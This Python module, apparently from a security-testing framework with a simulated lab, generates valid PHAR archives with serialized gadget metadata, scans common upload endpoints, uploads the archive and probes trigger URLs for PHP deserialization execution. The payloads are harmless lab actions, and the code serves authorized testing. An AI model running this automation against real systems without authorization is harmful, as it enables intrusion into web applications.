"""phar hunter（PHAR）：生成真实 phar 字节流 -> 找上传点 -> 上传 -> 触发。

三件事
    ① PHP 序列化/反序列化（多字节长度按**字节数**算，中文键也不会错位）
    ② 真实 phar 容器：stub + manifest_length + manifest(num_files/api/flags/alias/
       metadata/files...) + 签名(sha1) + "GBMB" 魔数。`assert_phar_format()` 能自证
       容器结构、元数据可反序列化、签名正确。
    ③ 上传/触发流程：探测常见上传点 -> 用无害 payload 探测可写性 -> 上传 phar ->
       逐个触发点尝试触发 -> 判定"靶场回显了执行结果"还是"上传成功但没触发"。

靶场侧说明（labs/phar/app.py）
    靶场**不是**真的 PHP 解释器：它模拟"phar 元数据被反序列化"这一步——把上传文件里的
    序列化片段取出来 unserialize，再按无害动作白名单执行（touch/echo）。所以验收证明的
    是"生成->上传->触发->回显"这条链路通，而不是"python 里跑通了 PHP 反序列化"。

无害动作白名单（靶场与探测器共用同一套语法）
    touch:<path>   在靶场机器上创建文件（内容固定），用于证明代码被执行
    echo:<text>    回显文本
"""
from __future__ import annotations

import hashlib
import struct
import zlib
from dataclasses import dataclass, field
from typing import Any, Iterable, Mapping

import httpx

# ---------------------------------------------------------------------------
# PHP 序列化
# ---------------------------------------------------------------------------
PHAR_API_VERSION = 0x0011  # 1.1.1
PHAR_SIG_MD5 = 0x0001
PHAR_SIG_SHA1 = 0x0002
PHAR_SIG_SHA256 = 0x0004
SIG_SIZES = {PHAR_SIG_MD5: 16, PHAR_SIG_SHA1: 20, PHAR_SIG_SHA256: 32}
SIG_NAMES = {PHAR_SIG_MD5: "md5", PHAR_SIG_SHA1: "sha1", PHAR_SIG_SHA256: "sha256"}
MAGIC = b"GBMB"
STUB = b"<?php __HALT_COMPILER(); ?>\r\n"
HALT = b"__HALT_COMPILER();"
PHAR_TIMESTAMP = 1_700_000_000  # 固定时间戳：构建结果可复现

DEFAULT_UPLOAD_PATHS: tuple[str, ...] = (
    "/upload",
    "/api/upload",
    "/file/upload",
    "/files/upload",
    "/admin/upload",
)
DEFAULT_TRIGGER_PATHS: tuple[str, ...] = (
    "/run?file={name}",
    "/run.php?file={name}",
    "/trigger?file={name}",
    "/index.php?action=run&file={name}",
)
UPLOAD_OK_HINTS = ("ok", "success", "uploaded", "stored", "saved", "true")
TRIGGER_OK_HINTS = ("triggered", "executed", "effect", "gadget")


def php_serialize(value: Any) -> bytes:
    """把 python 值写成 PHP 序列化字节串（长度按 UTF-8 字节数）。"""
    if value is None:
        return b"N;"
    if isinstance(value, bool):
        return b"b:1;" if value else b"b:0;"
    if isinstance(value, int):
        return b"i:%d;" % value
    if isinstance(value, float):
        return b"d:%s;" % repr(value).encode()
    if isinstance(value, str):
        raw = value.encode("utf-8")
        return b's:%d:"%s";' % (len(raw), raw)
    if isinstance(value, (bytes, bytearray)):
        raw = bytes(value)
        return b's:%d:"%s";' % (len(raw), raw)
    if isinstance(value, (list, tuple)):
        chunks = [b"a:%d:{" % len(value)]
        for index, item in enumerate(value):
            chunks.append(b"i:%d;" % index)
            chunks.append(php_serialize(item))
        chunks.append(b"}")
        return b"".join(chunks)
    if isinstance(value, Mapping):
        chunks = [b"a:%d:{" % len(value)]
        for key, item in value.items():
            if isinstance(key, bool) or not isinstance(key, (int, str)):
                key = str(key)
            chunks.append(php_serialize(key))
            chunks.append(php_serialize(item))
        chunks.append(b"}")
        return b"".join(chunks)
    raise TypeError(f"cannot serialize {type(value)!r} to PHP")


class PhpUnserializeError(ValueError):
    """序列化数据不合法。"""


class _Reader:
    def __init__(self, data: bytes) -> None:
        self.data = data
        self.pos = 0

    def eof(self) -> bool:
        return self.pos >= len(self.data)

    def expect(self, token: bytes) -> None:
        if not self.data.startswith(token, self.pos):
            raise PhpUnserializeError(f"expected {token!r} at {self.pos}")
        self.pos += len(token)

    def until(self, token: bytes) -> bytes:
        found = self.data.find(token, self.pos)
        if found < 0:
            raise PhpUnserializeError(f"missing {token!r} after {self.pos}")
        chunk = self.data[self.pos:found]
        self.pos = found + len(token)
        return chunk

    def token(self) -> tuple[bytes, bytes]:
        """读一个类型标记（诊断用）。"""
        if self.eof():
            raise PhpUnserializeError("unexpected end of data")
        kind = self.data[self.pos:self.pos + 1]
        self.pos += 1
        return kind, kind

    def read_value(self) -> Any:
        if self.eof():
            raise PhpUnserializeError("unexpected end of data")
        kind = self.data[self.pos:self.pos + 1]
        self.pos += 1
        if kind == b"N":
            self.expect(b";")
            return None
        self.expect(b":")
        if kind == b"b":
            raw = self.until(b";")
            return raw == b"1"
        if kind == b"i":
            return int(self.until(b";"))
        if kind == b"d":
            return float(self.until(b";"))
        if kind == b"s":
            length = int(self.until(b":"))
            self.expect(b'"')
            raw = self.data[self.pos:self.pos + length]
            if len(raw) != length:
                raise PhpUnserializeError("string shorter than declared length")
            self.pos += length
            self.expect(b'";')
            return raw.decode("utf-8", errors="replace")
        if kind == b"a":
            count = int(self.until(b":"))
            self.expect(b"{")
            items = {}
            for _ in range(count):
                key = self.read_value()
                items[key] = self.read_value()
            self.expect(b"}")
            if all(isinstance(key, int) for key in items) and list(items) == list(range(count)):
                return [items[index] for index in range(count)]
            return items
        if kind == b"O":
            name_len = int(self.until(b":"))
            self.expect(b'"')
            name = self.data[self.pos:self.pos + name_len].decode("utf-8", "replace")
            self.pos += name_len
            self.expect(b'":')
            count = int(self.until(b":"))
            self.expect(b"{")
            props: dict[str, Any] = {"__class__": name}
            for _ in range(count):
                key = self.read_value()
                props[str(key)] = self.read_value()
            self.expect(b"}")
            return props
        raise PhpUnserializeError(f"unsupported type marker {kind!r}")


def php_unserialize(data: bytes | str) -> Any:
    """PHP 反序列化（子集：N/b/i/d/s/a/O）。"""
    raw = data.encode("utf-8") if isinstance(data, str) else bytes(data)
    reader = _Reader(raw)
    value = reader.read_value()
    return value


def extract_serialized(blob: bytes) -> bytes | None:
    """从任意字节流里取出第一段看起来完整的序列化数组/对象。"""
    for marker in (b'a:', b'O:'):
        start = blob.find(marker)
        while start >= 0:
            depth = 0
            index = start
            while index < len(blob):
                char = blob[index:index + 1]
                if char == b"{":
                    depth += 1
                elif char == b"}":
                    depth -= 1
                    if depth == 0:
                        candidate = blob[start:index + 1]
                        try:
                            php_unserialize(candidate)
                        except Exception:  # noqa: BLE001
                            break
                        return candidate
                index += 1
            start = blob.find(marker, start + 1)
    return None


# ---------------------------------------------------------------------------
# phar 容器
# ---------------------------------------------------------------------------
def _crc32(data: bytes) -> int:
    return zlib.crc32(data) & 0xFFFFFFFF


def build_phar(
    metadata: Any,
    *,
    files: Mapping[str, bytes] | None = None,
    alias: str = "aias.phar",
    stub: bytes = STUB,
    signature: int = PHAR_SIG_SHA1,
) -> bytes:
    """构造一个真实结构的 phar（可被 `parse_phar` 自证）。"""
    if HALT not in stub:
        raise ValueError("phar stub must contain `__HALT_COMPILER();`")
    if signature not in SIG_SIZES:
        raise ValueError(f"unsupported signature flags {signature!r}")

    payload_files = dict(files) if files is not None else {"payload.txt": b"phar\n"}
    meta = php_serialize(metadata)
    alias_raw = alias.encode("utf-8")

    manifest = bytearray()
    manifest += struct.pack("<I", len(payload_files))
    manifest += struct.pack("<H", PHAR_API_VERSION)
    manifest += struct.pack("<I", 0)  # global flags
    manifest += struct.pack("<I", len(alias_raw)) + alias_raw
    manifest += struct.pack("<I", len(meta)) + meta
    for name, content in payload_files.items():
        name_raw = str(name).encode("utf-8")
        body = bytes(content)
        manifest += struct.pack("<I", len(name_raw)) + name_raw
        manifest += struct.pack("<I", len(body))          # uncompressed size
        manifest += struct.pack("<I", PHAR_TIMESTAMP)     # timestamp
        manifest += struct.pack("<I", len(body))          # compressed size
        manifest += struct.pack("<I", _crc32(body))       # crc32
        manifest += struct.pack("<I", 0o644)              # permissions
        manifest += struct.pack("<I", 0)                  # per-file metadata length

    body = bytearray()
    body += stub
    body += struct.pack("<I", len(manifest))
    body += manifest
    if signature == PHAR_SIG_MD5:
        digest = hashlib.md5(bytes(body)).digest()
    elif signature == PHAR_SIG_SHA256:
        digest = hashlib.sha256(bytes(body)).digest()
    else:
        digest = hashlib.sha1(bytes(body)).digest()
    body += struct.pack("<I", signature)
    body += digest
    body += MAGIC
    return bytes(body)


def _manifest_offset(blob: bytes) -> int:
    halt = blob.find(HALT)
    if halt < 0:
        raise ValueError("not a phar: `__HALT_COMPILER();` not found")
    end = halt + len(HALT)
    close = blob.find(b"?>", end, end + 8)
    if close >= 0:
        end = close + 2
    while end < len(blob) and blob[end:end + 1] in (b"\r", b"\n", b" ", b"\t"):
        end += 1
    return end


def parse_phar(blob: bytes) -> dict:
    """解析 phar 结构；任何不自洽都抛 ValueError。"""
    if blob[-4:] != MAGIC:
        raise ValueError("missing GBMB magic")
    offset = _manifest_offset(blob)
    (manifest_len,) = struct.unpack("<I", blob[offset:offset + 4])
    manifest = blob[offset + 4:offset + 4 + manifest_len]
    if len(manifest) != manifest_len:
        raise ValueError("truncated manifest")

    cursor = 0

    def take(fmt: str) -> Any:
        nonlocal cursor
        size = struct.calcsize(fmt)
        value = struct.unpack(fmt, manifest[cursor:cursor + size])[0]
        cursor += size
        return value

    def take_bytes(length: int) -> bytes:
        nonlocal cursor
        value = manifest[cursor:cursor + length]
        cursor += length
        return value

    num_files = take("<I")
    api_version = take("<H")
    flags = take("<I")
    alias_len = take("<I")
    alias = take_bytes(alias_len).decode("utf-8", "replace")
    meta_len = take("<I")
    meta_raw = take_bytes(meta_len)

    files = []
    for _ in range(num_files):
        name_len = take("<I")
        name = take_bytes(name_len).decode("utf-8", "replace")
        uncompressed = take("<I")
        timestamp = take("<I")
        compressed = take("<I")
        crc = take("<I")
        perms = take("<I")
        file_meta_len = take("<I")
        file_meta = take_bytes(file_meta_len)
        files.append(
            {
                "name": name,
                "uncompressed": uncompressed,
                "timestamp": timestamp,
                "compressed": compressed,
                "crc32": crc,
                "perms": oct(perms),
                "metadata_len": file_meta_len,
                "metadata": file_meta,
            }
        )

    sig_offset = offset + 4 + manifest_len
    (sig_flag,) = struct.unpack("<I", blob[sig_offset:sig_offset + 4])
    if sig_flag not in SIG_SIZES:
        raise ValueError(f"unsupported signature flag {sig_flag!r}")
    digest = blob[sig_offset + 4:sig_offset + 4 + SIG_SIZES[sig_flag]]
    signed_region = blob[:sig_offset]
    if sig_flag == PHAR_SIG_MD5:
        expected = hashlib.md5(signed_region).digest()
    elif sig_flag == PHAR_SIG_SHA256:
        expected = hashlib.sha256(signed_region).digest()
    else:
        expected = hashlib.sha1(signed_region).digest()

    return {
        "stub": blob[:offset],
        "api_version": hex(api_version),
        "flags": flags,
        "alias": alias,
        "metadata_raw": meta_raw,
        "metadata": php_unserialize(meta_raw) if meta_raw else None,
        "files": files,
        "signature": SIG_NAMES[sig_flag],
        "signature_valid": digest == expected,
        "manifest_len": manifest_len,
        "size": len(blob),
    }


def assert_phar_format(blob: bytes) -> dict:
    """自证：容器结构 + 元数据可反序列化 + 签名正确。返回解析结果。"""
    info = parse_phar(blob)
    checks = {
        "has_stub": HALT in info["stub"],
        "has_magic": blob[-4:] == MAGIC,
        "signature_valid": info["signature_valid"],
        "metadata_decoded": info["metadata"] is not None,
        "files_present": bool(info["files"]),
    }
    if not all(checks.values()):
        raise ValueError(f"phar self-check failed: {checks}")
    return {"checks": checks, **info}


# ---------------------------------------------------------------------------
# gadget payload
# ---------------------------------------------------------------------------
def gadget_payload(cmd: str) -> dict:
    """模拟一个"destruct 时执行 cmd"的 PHP 类（真实利用需要目标侧的 gadget 链）。"""
    return {"Cfg": {"cmd": cmd, "ttl": 0, "debug": False}}


def make_hit_path(default: str | None = None) -> str:
    import tempfile
    from pathlib import Path

    if default:
        return default
    return str(Path(tempfile.gettempdir()) / "phar_hit")


# ---------------------------------------------------------------------------
# 探测/上传/触发
# ---------------------------------------------------------------------------
@dataclass
class UploadProbe:
    path: str
    get_status: int | None = None
    post_status: int | None = None
    accepted: bool = False
    evidence: str = ""

    def as_dict(self) -> dict:
        return {
            "path": self.path,
            "get_status": self.get_status,
            "post_status": self.post_status,
            "accepted": self.accepted,
            "evidence": self.evidence[:200],
        }


class PharHunter:
    def __init__(
        self,
        base_url: str,
        *,
        client: httpx.Client | None = None,
        upload_paths: Iterable[str] = DEFAULT_UPLOAD_PATHS,
        trigger_paths: Iterable[str] = DEFAULT_TRIGGER_PATHS,
        filename: str = "aias_probe.phar",
        hit_path: str | None = None,
        timeout: float = 10.0,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self._client = client
        self._owns_client = client is None
        self.upload_paths = tuple(upload_paths)
        self.trigger_paths = tuple(trigger_paths)
        self.filename = filename
        self.hit_path = make_hit_path(hit_path)
        self.timeout = timeout

    @property
    def client(self) -> httpx.Client:
        if self._client is None:
            self._client = httpx.Client(timeout=self.timeout, trust_env=False)
        return self._client

    def close(self) -> None:
        if self._owns_client and self._client is not None:
            self._client.close()
            self._client = None

    def __enter__(self) -> "PharHunter":
        return self

    def __exit__(self, *exc: object) -> None:
        self.close()

    # -- 上传点探测 ---------------------------------------------------------
    def probe_upload_points(self) -> list[UploadProbe]:
        """先 GET 看有没有上传表单，再 POST 一个无害文件证明真的收。"""
        probes: list[UploadProbe] = []
        for path in self.upload_paths:
            probe = UploadProbe(path=path)
            try:
                resp = self.client.get(self.base_url + path)
                probe.get_status = resp.status_code
            except Exception as exc:  # noqa: BLE001
                probe.evidence = f"GET failed: {type(exc).__name__}"
                probes.append(probe)
                continue
            if resp.status_code == 404:
                probe.evidence = "GET 404 (no upload endpoint here)"
                probes.append(probe)
                continue
            try:
                post = self.client.post(
                    self.base_url + path,
                    params={"name": "aias_probe.txt"},
                    content=b"aias upload probe\n",
                    headers={"Content-Type": "application/octet-stream"},
                )
                probe.post_status = post.status_code
            except Exception as exc:  # noqa: BLE001
                probe.evidence = f"POST failed: {type(exc).__name__}"
                probes.append(probe)
                continue
            body = post.text.lower()
            hint = any(token in body for token in UPLOAD_OK_HINTS)
            probe.accepted = post.status_code in (200, 201, 202) and hint
            probe.evidence = f"GET {resp.status_code} POST {post.status_code} hint={hint}"
            probes.append(probe)
        return probes

    def find_upload_point(self) -> UploadProbe | None:
        for probe in self.probe_upload_points():
            if probe.accepted:
                return probe
        return None

    # -- 主流程 -------------------------------------------------------------
    def run(self) -> dict:
        probes = self.probe_upload_points()
        point = next((probe for probe in probes if probe.accepted), None)
        tested = [probe.as_dict() for probe in probes]
        if point is None:
            return {
                "status": "no_upload_point",
                "found": False,
                "detail": "no upload point found",
                "probed_paths": [probe.path for probe in probes],
                "tested": tested,
            }

        phar = build_phar(gadget_payload(f"touch:{self.hit_path}"))
        format_info = assert_phar_format(phar)
        payload_name = self.filename
        try:
            upload = self.client.post(
                self.base_url + point.path,
                params={"name": payload_name},
                content=phar,
                headers={"Content-Type": "application/octet-stream"},
            )
        except Exception as exc:  # noqa: BLE001
            return {
                "status": "upload_failed",
                "found": False,
                "detail": f"{type(exc).__name__}: {exc}",
                "upload_point": point.path,
                "tested": tested,
            }
        stored = payload_name
        try:
            body = upload.json()
            if isinstance(body, dict):
                stored = str(body.get("name") or body.get("filename") or payload_name)
        except Exception:  # noqa: BLE001
            body = {}

        triggers = []
        effect: dict | None = None
        for template in self.trigger_paths:
            url = template.format(name=stored)
            try:
                resp = self.client.get(self.base_url + url)
            except Exception as exc:  # noqa: BLE001
                triggers.append({"url": url, "error": type(exc).__name__})
                continue
            payload = {}
            try:
                parsed = resp.json()
                payload = parsed if isinstance(parsed, dict) else {}
            except Exception:  # noqa: BLE001
                payload = {"text": resp.text[:200]}
            hit = bool(payload.get("triggered")) or any(
                token in resp.text.lower() for token in TRIGGER_OK_HINTS
            )
            triggers.append(
                {
                    "url": url,
                    "status": resp.status_code,
                    "triggered": hit,
                    "response": payload,
                }
            )
            if hit:
                effect = {"url": url, "status": resp.status_code, "response": payload}
                break

        found = effect is not None
        return {
            "status": "exploited" if found else "upload_ok_not_triggered",
            "found": found,
            "upload_point": point.path,
            "upload_status": upload.status_code,
            "uploaded_name": stored,
            "hit_path": self.hit_path,
            "payload": {
                "filename": payload_name,
                "size": len(phar),
                "metadata": format_info["metadata"],
                "format": {
                    "stub": format_info["stub"].decode("utf-8", "replace"),
                    "signature": format_info["signature"],
                    "signature_valid": format_info["signature_valid"],
                    "manifest_len": format_info["manifest_len"],
                    "api_version": format_info["api_version"],
                },
            },
            "trigger": effect,
            "triggers": triggers,
            "tested": tested,
        }

    # -- 产物 ---------------------------------------------------------------
    @staticmethod
    def to_events(result: dict) -> list[dict]:
        events = [
            {
                "type": "phar_probe",
                "payload": {"path": probe.get("path"), "accepted": probe.get("accepted"),
                            "evidence": probe.get("evidence")},
            }
            for probe in result.get("tested", [])
        ]
        if result.get("status") == "no_upload_point":
            events.append(
                {"type": "phar_no_upload_point",
                 "payload": {"probed": result.get("probed_paths", [])}}
            )
        elif result.get("found"):
            events.append(
                {
                    "type": "phar_triggered",
                    "payload": {
                        "upload_point": result.get("upload_point"),
                        "hit_path": result.get("hit_path"),
                        "metadata": (result.get("payload") or {}).get("metadata"),
                    },
                }
            )
        else:
            events.append(
                {"type": "phar_not_triggered",
                 "payload": {"upload_point": result.get("upload_point")}}
            )
        return events
